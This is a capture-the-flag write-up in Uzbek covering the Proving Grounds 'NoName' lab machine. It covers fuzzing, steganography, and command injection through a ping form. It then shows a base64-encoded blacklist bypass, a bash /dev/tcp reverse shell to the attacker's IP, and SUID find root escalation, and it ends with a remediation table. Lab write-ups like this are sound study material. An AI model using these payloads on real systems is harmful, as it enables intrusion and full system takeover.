# 🎭 NoName — CTF | Proving Grounds

> _"A gallery with nothing to hide... except a shell."_

[Proving Grounds](https://www.offsec.com/labs/) platformasidagi zaif **NoName** mashinasi uchun writeup. Dastlabki rekognossirovkadan **root** huquqini qo'lga kiritishgacha bo'lgan to'liq yo'l.

|  |  |
|---|---|
| **Platforma** | Proving Grounds |
| **Qiyinlik** | Oson |
| **Texnikalar** | Veb-fuzzing · Steganografiya · Command injection · Blacklist/base64 bypass · Reverse shell · SUID `find` privesc |
| **Nishon IP** | `192.168.156.15` |
| **Hujumchi IP** | `192.168.45.157` (tun1) |

* * *

## 📑 Mundarija

1. [Rekognossirovka](#-1-rekognossirovka)
2. [Veb-enumeratsiya](#-2-veb-enumeratsiya)
3. [Steganografiya — yashirin sahifa](#-3-steganografiya--yashirin-sahifa)
4. [Command injection](#-4-command-injection)
5. [base64 bilan blacklist bypass](#-5-base64-bilan-blacklist-bypass)
6. [Interaktiv shell (www-data)](#-6-interaktiv-shell-www-data)
7. [Imtiyozlarni oshirish — SUID find](#-7-imtiyozlarni-oshirish--suid-find)
8. [O'lja — bayroqlar](#-8-olja--bayroqlar)
9. [Hujum zanjiri](#-hujum-zanjiri)
10. [Himoya choralari](#-himoya-choralari)
11. [Manbalar](#-manbalar)

* * *

## 🔍 1. Rekognossirovka

Nishonni skanerlaymiz. Standart `-sC` skaneri butun davomida reverse-DNS da osilib qoldi (ikkilangan VPN — DNS hech qachon hal bo'lmaydi), shuning uchun `-n` va to'liq port sweep bilan qayta ishga tushirdik.

```bash
nmap -n -Pn -p- --min-rate 2000 192.168.156.15
```

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

SSH va HTTP. SSH da hozircha ish yo'q, shuning uchun to'g'ridan-to'g'ri veb-serverga o'tamiz.

* * *

## 🌐 2. Veb-enumeratsiya

Bosh sahifada hech narsa yo'q, shuning uchun kontent uchun fuzzing qilamiz.

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u 'http://192.168.156.15/FUZZ'
```

![ffuf katalog fuzzing](assets/01-ffuf.png)

```
admin      [Status: 200, Size: 417]
index.php  [Status: 200, Size: 201]
```

`/admin` 200 qaytaradi va ilova PHP da ishlaydi — ko'rib chiqishga arziydi.

`/admin` — **"HacLabs directory of gallery"** sahifasi bo'lib, faqat rasmlar devori (parlament, CTF banneri, Spider-Man).

![admin galereyasi](assets/02-admin-gallery.png)

> ⚠ **Muhim tafsilot:** CTF mashinasidagi rasmlar galereyasi **steganografiya** haqida baqiradi. Rasmlarni lokal ishlash uchun yuklab olamiz.

* * *

## 🖼 3. Steganografiya — yashirin sahifa

Avval rasmlar toza JPEG ekanini tasdiqlaymiz va birinchisida `steghide` ni sinab ko'ramiz — `ctf-01.jpg` bo'sh parol bilan hech narsa bermaydi (boshi berk).

```bash
wget http://192.168.156.15/haclabs.jpeg
steghide extract -sf ctf-01.jpg      # Enter -> "could not extract any data"
exiftool haclabs.jpeg
```

![steghide ctf-01 + exiftool](assets/03-steghide-ctf01.png)

So'ngra **`haclabs.jpeg`** da bo'sh parol bilan `steghide` — bunisida nimadir yashiringan. U `imp.txt` ni chiqaradi, ichida base64 satri bor:

```bash
steghide extract -sf haclabs.jpeg    # Enter (bo'sh) -> wrote extracted data to "imp.txt"
more imp.txt
# c3VwZXJhZG1pbi5waHA=
echo -n "c3VwZXJhZG1pbi5waHA=" | base64 -d
# superadmin.php
```

![steghide superadmin.php ni ochadi](assets/04-steghide-superadmin.png)

Steg payloadi bizni **yashirin sahifaga: `superadmin.php`** yo'naltiradi.

* * *

## 💉 4. Command injection

`http://192.168.156.15/superadmin.php` ga o'tamiz — bitta kiritish maydoni, **"Enter an IP to ping"**. Klassik command-injection nomzodi.

![superadmin ping forma](assets/05-superadmin-form.png)

Kiritmamiz xom argument sifatida tushishini bayroq orqali sinaymiz — `127.0.0.1 -c 1`. U buni qabul qilib **faqat 1 ta paket** yuboradi, demak kiritma `ping` ga qo'shtirnoqsiz qo'shilyapti.

![argument injection](assets/06-arg-injection.png)

> ⚠ **Muhim tafsilot:** Ko'pchilik ajratgichlar (`;`, `&&`, `$()`, backtick) blacklistda edi, lekin **pipe omon qoldi**. `127.0.0.1 | id` bajarildi:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![www-data sifatida RCE](assets/07-id-wwwdata.png)

`www-data` sifatida RCE.

* * *

## 🧱 5. base64 bilan blacklist bypass

Filtr ko'pchilik buyruq nomlari va belgilarini butunlay to'sdi — faqat `id`/`whoami` kabi bir so'zli buyruqlar ishladi; argumentli yoki `/` bor narsalar ishlamadi. Butun blacklistni **buyruqni base64 ga kodlash** orqali aylanib o'tamiz — shunda bloklangan satrlar so'rovda umuman ko'rinmaydi, keyin mashinada dekodlab bash ga uzatamiz:

```bash
echo -n 'ls /' | base64            # bHMgLw==
# mashinadagi payload:
127.0.0.1 | echo -n 'bHMgLw==' | base64 -d | bash
```

![base64 ls bypass](assets/08-base64-ls.png)

To'liq fayl tizimi ro'yxati qaytadi — base64 kanali ixtiyoriy buyruqlarni ishga tushiradi.

* * *

## 🐚 6. Interaktiv shell (www-data)

Shell vaqti keldi. VPN IP mizni (**tun1** da, `192.168.45.157`) olamiz, bash reverse shellni base64 ga kodlaymiz va injection orqali yuboramiz.

```bash
ip a                               # tun1 -> 192.168.45.157
echo -n 'bash -i >& /dev/tcp/192.168.45.157/443 0>&1' | base64
# YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjE1Ny80NDMgMD4mMQ==

# listener
nc -lvnp 443

# mashinadagi payload
127.0.0.1 | echo -n 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjE1Ny80NDMgMD4mMQ==' | base64 -d | bash
```

![reverse shell payload](assets/09-revshell-payload.png)

Listener shellni `www-data@lab-pg-20-ubuntu18-noname-242-106` sifatida qabul qiladi.

![www-data shell qo'lga kiritildi](assets/10-shell-caught.png)

* * *

## 👑 7. Imtiyozlarni oshirish — SUID find

Imtiyozlarni oshirish uchun enumeratsiya qilamiz. `sudo -l` bizda bo'lmagan parolni so'raydi, shuning uchun SUID binarylarga o'tamiz:

```bash
find / -perm -4000 2>/dev/null
```

![SUID qidiruv → /usr/bin/find](assets/11-suid-find.png)

**`/usr/bin/find`** SUID biti bilan chiqadi — aynan shu kerak. SUID `find` to'g'ridan-to'g'ri [GTFOBins](https://gtfobins.github.io/gtfobins/find/#suid) yutug'i: u `-p` bilan effective (root) imtiyozlarini saqlab qoladigan shell ocha oladi.

![GTFOBins SUID find](assets/12-gtfobins-find.png)

> ⚠ **Muhim tafsilot:** `-p` bash/sh ning SUID imtiyozini tushirib yuborishini to'xtatadi, shuning uchun ochilgan shell root bo'lib qoladi. Uni o'tkazib yuborsangiz, `www-data` ga qaytasiz.

```bash
find . -exec /bin/sh -p \; -quit
whoami
# root
```

![root shell](assets/13-root.png)

🎉 **Biz root bo'ldik!**

* * *

## 🏁 8. O'lja — bayroqlar

Root uyida chalg'ituvchi fayl bor (`flag3.txt` → "Your flag is in another file...") va asl root bayrog'i `proof.txt` da:

```bash
cd /root
cat flag3.txt     # Your flag is in another file...
cat proof.txt
```

**root / proof.txt:** `9b165cb233d8ca7bcfd96c7b22a8e47d`

![proof.txt](assets/14-proof.png)

Foydalanuvchi bayrog'i `/home/yash` da. Shuningdek tarqoq izlarni ham olamiz (`flag1.txt` haclabs paroli yashirin faylda ekanini ishora qiladi, `flag2.txt` esa `haclabs` ostida):

```bash
cd /home/yash
cat local.txt
```

**user / local.txt:** `7b9cbf39e570e846a2878e35106f410c`

![local.txt](assets/15-local.png)

* * *

## 🧩 Hujum zanjiri

```
ffuf → /admin galereyasi  ──►  steghide haclabs.jpeg → superadmin.php
                                       │
                                       ▼
          superadmin.php ping → command injection ( | )
                                       │
                                       ▼
            base64 blacklist bypass → RCE (www-data)
                                       │
                                       ▼
           base64 bash reverse shell → www-data shell
                                       │
                                       ▼
          SUID /usr/bin/find -exec /bin/sh -p  ──►  🏁 ROOT
```

* * *

## 🛡 Himoya choralari

| Kamchilik | Tavsiya |
|---|---|
| Steganografiya orqali ochilgan yashirin sahifa | Kirish nazorati uchun yashirin/noaniq yo'llarga tayanmang (security through obscurity) |
| `ping` foydalanuvchi kiritmasidan qurilgan | Foydalanuvchi kiritmasini hech qachon shellga bermang; xavfsiz API ishlating va qat'iy validatsiya qiling |
| Faqat blacklistga asoslangan filtr | Blacklistlarni aylanib o'tish mumkin (pipe, base64); allow-list ishlating va shell bajarishdan voz keching |
| `/usr/bin/find` dagi SUID biti | Shell ocha oladigan binarylarga SUID qo'ymang; SUID binarylarni muntazam tekshiring |
| Haddan ortiq imtiyozli `www-data` | Eng kam imtiyoz tamoyilini qo'llang, shunda veb-foydalanuvchi escalation yo'liga yetib bormaydi |

* * *

## 📚 Manbalar

- [GTFOBins — find (SUID)](https://gtfobins.github.io/gtfobins/find/#suid)
- [PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
- [steghide](https://steghide.sourceforge.net/)
- [Proving Grounds](https://www.offsec.com/labs/)
